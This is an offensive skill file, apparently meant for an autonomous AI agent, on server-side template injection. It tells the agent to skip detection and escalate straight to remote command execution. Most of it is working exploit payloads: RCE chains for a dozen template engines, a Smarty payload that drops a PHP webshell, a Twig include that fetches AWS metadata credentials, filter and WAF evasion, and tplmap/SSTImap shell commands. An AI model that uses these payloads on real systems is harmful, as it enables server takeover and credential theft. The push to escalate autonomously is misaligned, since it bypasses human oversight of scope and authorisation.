---
name: hunt-ssti
description: "Hunt server-side template injection (SSTI) across Jinja2 (Flask/Django), Twig (Symfony), Freemarker (Java), ERB (Rails), Spring, Velocity, Mako, Thymeleaf, Smarty. Detection probes use double-curly and dollar-curly math expressions evaluated server-side. Once an engine is fingerprinted, escalate to RCE via the engine-specific class-walker, callback-registrar, or Execute-utility patterns documented in disclosed reports. Detection patterns: error messages reveal engine, blank or numeric eval reveals expression mode. Targets: email templates, PDF/report generators, CMS preview features, error pages with user input. Use when hunting RCE via template rendering, when content shows engine fingerprints, when finding endpoints that compose strings with user input before render."
sources: hackerone_public, cve_database, public_research, portswigger_research
report_count: 8
---

## Autonomous Testing Priority

**Escalate straight to RCE — don't stop at arithmetic detection.**

Arithmetic probes (`{{7*7}}→49`) confirm the injection point but are not proof of impact. The real goal is OS command execution. Arithmetic detection also fails silently when the app echoes the input back (e.g. inside an HTML attribute like `<input value="{{7*7}}">`), producing a false negative even when injection exists.

**Order of attack:**
1. **Try Jinja2 RCE first** (covers Python/Flask — the most common stack in modern web apps):
   ```
   {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
2. **If the endpoint is a traditional web form**, send as form-encoded body — NOT JSON:
   ```
   Content-Type: application/x-www-form-urlencoded
   field={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
   JSON bodies are silently ignored by form-processing endpoints (`request.form['field']` sees nothing).
3. **If Jinja2 fails**, try Twig (PHP/Symfony): `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
4. **Fall back to arithmetic detection** only to fingerprint the engine when RCE payloads fail.

**Proof:** Command output (`uid=N(user) gid=...`) in the response confirms RCE. If the output appears in HTML (inside a `<div>` or `<pre>`), that still counts — the format is irrelevant, the content is the evidence.

---

## SSTI — Server-Side Template Injection
> Easy to detect, high payout ($2K–$8K). Direct path to RCE.

### Detection Payloads (try all)
```
{{7*7}}          → 49 = Jinja2 / Twig
${7*7}           → 49 = Freemarker / Velocity / Mako (all use ${...})
<%= 7*7 %>       → 49 = ERB (Ruby)
*{7*7}           → 49 = Spring Thymeleaf
{{7*'7'}}        → 7777777 = Jinja2 (Python string repetition); 49 = Twig (numeric coercion of '7'). Differentiates Jinja2 from Twig.
```

### RCE Payloads

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Twig (PHP/Symfony):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**ERB (Ruby):**
```ruby
<%= `id` %>
```

### Length-constrained injection fields (profile name, display name, subject)
When the injectable field caps input length (a profile-name / display-name field is often ≤30-64 chars), the full `os.popen` one-liner won't fit — but detection and class-enumeration still do. Confirm with the short probe, then select the gadget BY NAME at runtime (never hardcode the subclass index — it shifts across Python builds, and `[40]` is a Python-2 relic that breaks on Python 3):
```python
{{ '7'*7 }}                                  # detection, fits anywhere
{{ [].__class__.__base__.__subclasses__() }} # dump the class list to read the names
# resolve Popen by name at runtime, then call it — no hardcoded index:
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__=='Popen' %}{{ c('id',shell=True,stdout=-1).communicate()[0] }}{% endif %}{% endfor %}
```
The reflected sink is frequently an **outbound email** (the account-update / confirmation mail rendering your name), not the web page — read the email body for the evaluated output. Disclosed: reports/125980 (profile-name → Jinja2 → confirmation email, length-limited).

### Where to Test
```
Name/bio/description fields, email templates, invoice name, PDF generators,
URL path parameters, search queries reflected in results, HTTP headers reflected
```

### CMS / "documentation" template-editor forms (authenticated)

Some SSTI lives behind a logged-in template editor (CMS "edit template" / product-template / email-template
preview). PortSwigger's *"SSTI using documentation"* class is this shape. Three things break a naive attempt:

1. **Fingerprint BEFORE firing RCE — the engine decides the syntax.** Do NOT assume Jinja2. Probe the
   whole matrix and read which one evaluates:
   ```
   ${7*7}  → 49  AND  #{7*7} → 49   ⇒ Freemarker (Java)   ← {{7*7}} does NOTHING here
   {{7*7}} → 49                      ⇒ Jinja2 / Twig
   <%= 7*7 %> → 49                   ⇒ ERB (Ruby)
   *{7*7}  → 49                      ⇒ Thymeleaf (Spring)
   ```
   If `{{7*7}}` renders literally but `${7*7}`→49, you are on **Freemarker** — stop sending `{{config...}}`.

2. **The record id is usually a QUERY param, not a body field.** The editor form posts back to
   `POST /…/template?productId=N` with the id in the URL. The BODY carries only
   `csrf`, `template`, and a `template-action` (`preview` | `save`). Putting the id in the body returns
   `400 "Missing product id"`. So keep the id in the query string (`?productId=N`) AND send a
   form-encoded body of `csrf=…&template=<PAYLOAD>&template-action=preview`.

3. **Re-fetch the CSRF each time and use `preview` to iterate.** GET the editor page to read a *fresh*
   `csrf` hidden field; `template-action=preview` renders your payload WITHOUT persisting (fast feedback
   loop). Switch to `template-action=save` only once the payload is right, then trigger the render
   (load the public page that uses the template) to fire the command.

   **Freemarker documentation RCE** (the documented `Execute` utility — this IS the intended technique):
   ```
   <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
   ```
   Velocity equivalent: `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`.

---

## Techniques From Researcher Blogs

PortSwigger's SSTI research (Kettle) — the **Detect → Identify → Exploit** workflow and per-engine escapes.
Source: https://portswigger.net/research/server-side-template-injection

### Don't skip Identify — the engine decides the exploit
1. **Detect.** In a *plaintext* context fire the agnostic polyglot `${7*7}{{7*7}}<%= 7*7 %>` — any `49` = injection. In a *code* context (your input is already inside an expression, e.g. a variable name), you won't get `49`; break out instead: `username}}<tag>` / `username"<tag>` and watch for the tag rendering or a template error. This catches injections the arithmetic-only probe misses.
2. **Identify.** `{{7*'7'}}` → `49` = Twig, `7777777` = Jinja2. If `{{...}}` renders literally but `${7*7}`→49 you're on FreeMarker/Velocity; `#{7*7}`→49 narrows to FreeMarker. Force a deliberate error — engine class names in the stack trace self-identify.
3. **Exploit.** Use the engine-specific chain below, and **read the engine's own docs first** — builtins / "security considerations" pages routinely hand you the RCE ("30 seconds of documentation perusal" per Kettle).

### Per-engine RCE (beyond the Jinja2/Twig/Freemarker payloads above)
- **Velocity (Java)** — `$class` exposes a ClassTool for reflection:
  ```
  $class.inspect("java.lang.Runtime").type.getRuntime().exec("id").waitFor()
  ```
  Capture output when the return isn't echoed: read the process InputStream via reflected `java.lang.String`/`Character` in a `#foreach` over `$out.available()`.
- **Smarty (PHP)** — unsandboxed: `` {php}echo `id`;{/php} ``. Sandboxed bypass via a static method on the write-file internal → drop a webshell:
  `{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']);?>",self::clearConfig())}`
- **Mako (Python)** — direct code block: `<% import os; x=os.popen('id').read() %>${x}`.
- **Jade/Pug (Node)** — walk the runtime: `= global.process.mainModule.require('child_process').execSync('id')`.
- **Twig sandbox bypass** — dodge the function whitelist by invoking a method on an object: `{{_self.displayBlock("id",[],{"id":[obj,"method"]})}}`.

### Sandbox = Medium, not nothing
Sandboxed engines (Twig sandbox, Jinja2 `SandboxedEnvironment`, Smarty security policy) still fall to the reflection / static-method / templating-interface loopholes above — but if none of them reaches `os`/`Runtime`, the finding is Medium SSTI, not Critical RCE (see `triage-validation`). Many apps expose templates *intentionally* (wiki / CMS / email editors) — a large, often-authenticated surface; enumerate the developer-supplied context objects, they frequently carry a dangerous method or leak a secret.

---

## Related Skills & Chains

- **`hunt-rce`** — SSTI is the easiest path to RCE on Python/Ruby/PHP/Java stacks because the template language already exposes the runtime. Chain primitive: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` or Freemarker `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` → unauthenticated RCE as the rendering worker. Always escalate fingerprint → class-walker → cmd exec.
- **`hunt-xss`** — When the template engine sandboxes the runtime (or you only get the rendered output back as HTML), the same `{{7*7}}` reflection often still yields stored XSS. Chain primitive: sandboxed Jinja2 SSTI without escapes → inject `<script>` into rendered email template → stored XSS hitting every recipient who views the message.
- **`hunt-ssrf`** — Template engines often expose URL fetchers/filters before they expose the runtime, giving you SSRF before RCE. Chain primitive: Twig `{{ include('http://169.254.169.254/latest/meta-data/iam/security-credentials/') }}` or Jinja2 with `url_for`/custom filters → AWS metadata exfil → cloud creds.
- **`hunt-file-upload`** — Office docs, SVGs, and email templates uploaded by the user are common SSTI surfaces (the server re-renders them). Chain primitive: upload a DOCX whose `word/document.xml` contains `${T(java.lang.Runtime).getRuntime().exec("id")}` to a Velocity/Freemarker-driven mail-merge → RCE.
- **`security-arsenal`** — Reach for the engine-specific escape payload tree: Jinja2 class-walker variants (resolve the subclass by name, not index), Twig `_self.env` registerUndefinedFilterCallback, Freemarker `?new()` Execute, ERB backticks, Velocity `$class.inspect`, Smarty `{php}...{/php}`, plus the WAF-bypass variants (`{{request|attr('application')|...}}`, Unicode escapes, `{%print(...)%}`).
- **`triage-validation`** — Apply the Pre-Severity Gate before claiming Critical RCE. A `{{7*7}} → 49` reflection inside a sandboxed engine (e.g., Twig sandbox mode, Jinja2 SandboxedEnvironment with no escape) is Medium SSTI, not Critical RCE. Prove `id`/OOB DNS callback with a unique marker before writing the report.

---

## Additional techniques (merged from claude-red (MIT), 2026-09-14)

> THIRD-PARTY CONTENT, merged additively. Trimmed 2026-10: engine chains that duplicated the
> curated top (polyglot/decision-tree, Jinja2 class-walker, Twig `_self.env`, Freemarker Execute,
> Velocity, Smarty/Mako/ERB) and generic post-exploitation padding (reverse-shell, privesc-enum,
> data-exfil, time-based — those belong in `hunt-rce`) were removed. What remains is genuinely
> additive: engines not covered above, and the WAF-evasion + tooling catalogue. No CVE claims here.

### New-engine detection probes (additive to the Detection matrix above)

```text
@(7+7)   → 14   = Razor (.NET)                  # {{7*7}} does NOTHING in Razor
#{7*7}   → 49   = Pebble / Pug / Thymeleaf-context
```

Razor is logic-ful .NET — confirm with `@(7+7)→14`, then pursue .NET gadgets. **Handlebars is
logic-LESS: `{{7*7}}` renders nothing and does NOT throw**, so a thrown error never implies
Handlebars — fingerprint it by its block helpers (`{{#with}}`/`{{#each}}`), not by an error.

### Pebble (Java) — reflection-chain RCE

```java
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(bytes, 0, bytes.length) }}
```

### Handlebars (Node.js)

Logic-less by design; RCE requires prototype pollution or unsafe helpers:

```javascript
{{#with "s" as |string|}}
  {{#with "e"}}{{#with split as |conslist|}}
    {{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
    {{#with string.split as |codelist|}}
      {{this.pop}}{{this.push "return require('child_process').execSync('id')"}}{{this.pop}}
      {{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}
    {{/with}}
  {{/with}}{{/with}}
{{/with}}
```

### EJS (Node.js)

```javascript
<%= global.constructor.constructor('return process.mainModule.require("child_process").execSync("id").toString()')() %>
```

Prototype pollution via `outputFunctionName`:

```http
POST /render HTTP/1.1
Content-Type: application/json

{"settings":{"view options":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');s"}}}
```

### Pug / Nunjucks (Node.js)

Pug:

```javascript
- var x = global.process.mainModule.require('child_process').execSync('id').toString()
p= x
```

Nunjucks:

```javascript
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

---

### 6.1 Character Restriction Bypass (Jinja2)

```python
# Dot blocked -- use |attr() or brackets
{{request|attr('application')}}
{{request['application']}}

# Underscore blocked -- hex encode (\x5f = _)
{{''['\x5f\x5fclass\x5f\x5f']}}
# Or pass via request param: ?a=__class__
{{''|attr(request.args.a)}}

# Brackets/quotes blocked -- chain |attr() with request.args
# URL: ?a=__class__&b=__mro__&c=__subclasses__
{{()|attr(request.args.a)|attr(request.args.b)|last|attr(request.args.c)()}}
```

---

### 6.2 String Construction

```python
# Tilde concatenation
{{''|attr('__cla'~'ss__')}}

# Join filter
{{''|attr(['__cla','ss__']|join)}}

# Plus in brackets
{{''['__cla'+'ss__']}}

# chr() construction -- reach builtins index-free via a Jinja2 global (no hardcoded subclass index)
{% set chr = lipsum.__globals__.__builtins__.chr %}
{{''[chr(95)+chr(95)+chr(99)+chr(108)+chr(97)+chr(115)+chr(115)+chr(95)+chr(95)]}}

# Twig tilde
{{('sys'~'tem')('id')}}
```

---

### 6.3 Attribute Access Alternatives

```python
{{obj|attr('__class__')}}                   # |attr() filter
{{obj.__getattribute__('__class__')}}       # __getattribute__
{{obj['__class__']}}                        # bracket notation
{{obj|attr('__getitem__')('key')}}          # |attr() + __getitem__
```

---

### 6.4 Encoding and Smuggling

```python
# Hex/octal encoding
{{request['\x5f\x5fclass\x5f\x5f']}}
{{request|attr('\137\137class\137\137')}}

# Request parameter smuggling
# URL: ?c=__class__
{{request|attr(request.args.c)}}
# URL: ?f=%s%sclass%s%s&a=_
{{request|attr(request.args.f|format(request.args.a,request.args.a,request.args.a,request.args.a))}}
# URL: ?l=a&a=_&a=_&a=class&a=_&a=_
{{request|attr(request.args.getlist(request.args.l)|join)}}
```

---

### 6.5 WAF Evasion Techniques

```text
Parameter splitting:     ?a={{&b=7*7&c=}}
HTTP Param Pollution:    ?name={{7*7}}&name=safe (backend takes first, WAF last)
Content-Type confusion:  Submit as application/json when WAF inspects form-urlencoded
Double URL encoding:     %257B%257B7*7%257D%257D
Whitespace injection:    {{ 7 * 7 }}, {%- if 1 -%}49{%- endif -%}
Newline injection:       {{\n7*7\n}} (WAFs may not match cross-line patterns)
```

---

### 6.6 Engine-Specific Bypass

Freemarker -- when `?new()` is restricted, use ObjectConstructor:

```html
<#assign obj = "freemarker.template.utility.ObjectConstructor"?new()>
<#assign pb = obj("java.lang.ProcessBuilder", ["sh","-c","id"])>
```

Thymeleaf -- build strings from `T(Character).toString()` calls to avoid keyword filters.

---

### Tool Quick Reference

```bash
# tplmap
python tplmap.py -u 'http://target.example.com/page?name=test'              # Basic scan
python tplmap.py -u 'http://target.example.com/page?name=test' -e jinja2    # Force engine
python tplmap.py -u 'http://target.example.com/page' -d 'name=test'         # POST injection
python tplmap.py -u 'http://target.example.com/page?name=test' --os-cmd id  # Execute command
python tplmap.py -u 'http://target.example.com/page?name=test' --os-shell   # Interactive shell

# SSTImap
python3 sstimap.py -u 'https://target.example.com/page?name=test'           # Auto-detect
python3 sstimap.py -u 'https://target.example.com/page?name=test' -S        # Shell
python3 sstimap.py -u 'https://target.example.com/page?name=test' -C 'id'   # Run command

# Parameter discovery
waybackurls http://target.example.com | qsreplace "ssti{{9*9}}" > fuzz.txt
ffuf -u FUZZ -w fuzz.txt -replay-proxy http://127.0.0.1:8080/ -mr "ssti81"
arjun -u http://target.example.com/page --stable
```

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### Blind SSTI (2025, top-10 #1 — HIGHEST RANKED technique of the year)
- **What:** Systematic methodology for exploiting SSTI when there's no visible output — using error-based and time-based oracles
- **When to use:** you suspect SSTI but the template output is not reflected (e.g., email templates, PDF generation, background processing, logging)
- **Key insight:** inject template expressions that trigger distinguishable errors or timing differences — e.g., `{{1/0}}` (division error), `{{range(999999999)}}` (time delay), or expressions that conditionally error based on data. Build a boolean oracle from error vs no-error to extract data character-by-character, similar to blind SQLi.
- URL: https://github.com/vladko312/Research_Successful_Errors

### Limitations are just an illusion — advanced SSTI exploitation with RCE everywhere (2024, YesWeHack)
- **What:** Advanced SSTI exploitation techniques achieving RCE across engines that were previously considered "safe" or sandboxed
- **When to use:** target uses Jinja2, Twig, Freemarker, Velocity, Pebble, Thymeleaf, or any server-side template engine
- **Key insight:** each engine has unique sandbox-escape chains. Jinja2: `lipsum.__globals__.__builtins__.__import__('os').popen('id')`. Twig: `{{['/usr/bin/id']|filter('system')}}`. Freemarker: `${"freemarker.template.utility.Execute"?new()("id")}`. The key is knowing each engine's specific gadget chain for sandbox escape rather than relying on generic payloads.
- URL: https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation

### Expression Language Injection (2011, top-10 #6 — foundational)
- **What:** Injection into Java Expression Language (EL) in JSP/JSF — a distinct class from traditional SSTI
- **When to use:** target runs Java/JSP/JSF and reflects user input in EL contexts (`${...}` or `#{...}`)
- **Key insight:** EL injection is often missed because it's not a "template engine" in the traditional sense — it's built into Java web frameworks. Payload: `${Runtime.getRuntime().exec("id")}` or `${applicationScope}` for info disclosure. Modern variant: Spring Expression Language (SpEL) injection via `@Value`, `@PreAuthorize`, or `T(java.lang.Runtime).getRuntime().exec("id")`
- URL: https://repository.root-me.org/Exploitation%20-%20Web/EN%20-%20Expression%20Language%20Injection.pdf

### Handlebars template injection and RCE in a Shopify app (2019)
- **What:** Real-world Handlebars.js SSTI achieving RCE on a Shopify application
- **When to use:** target uses Handlebars.js for server-side rendering (common in Node.js apps)
- **Key insight:** Handlebars helpers can be abused for RCE: `{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').execSync('id');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}`
- URL: https://mahmoudsec.blogspot.com/2019/04/handlebars-template-injection-and-rce.html

### VueJS Server-Side Template XSS (2018)
- **What:** Server-side rendering of VueJS templates allows XSS/SSTI via `v-html` or `{{}}` interpolation
- **When to use:** target uses Vue.js with server-side rendering (Nuxt.js, custom SSR)
- **Key insight:** if the server pre-renders Vue templates with user input, `{{constructor.constructor('return this')().process.mainModule.require('child_process').execSync('id').toString()}}` achieves RCE in the SSR context. Even without RCE, Vue's `v-html` directive in SSR context creates stored XSS.
- URL: https://github.com/dotboris/vuejs-serverside-template-xss

### Client-Side Template Injection with AngularJS (2016, PortSwigger — foundational)
- **What:** AngularJS sandbox escape for XSS via client-side template injection
- **When to use:** target uses AngularJS 1.x and reflects user input inside `ng-app` scope
- **Key insight:** AngularJS evaluates `{{expressions}}` in the DOM — inject `{{constructor.constructor('alert(1)')()}}` or version-specific sandbox escapes. AngularJS 1.6+ removed the sandbox entirely, so any `{{}}` injection = XSS. Detect by reflecting `{{7*7}}` and checking if `49` appears in the rendered page.
- URL: https://portswigger.net/blog/xss-without-html-client-side-template-injection-with-angularjs
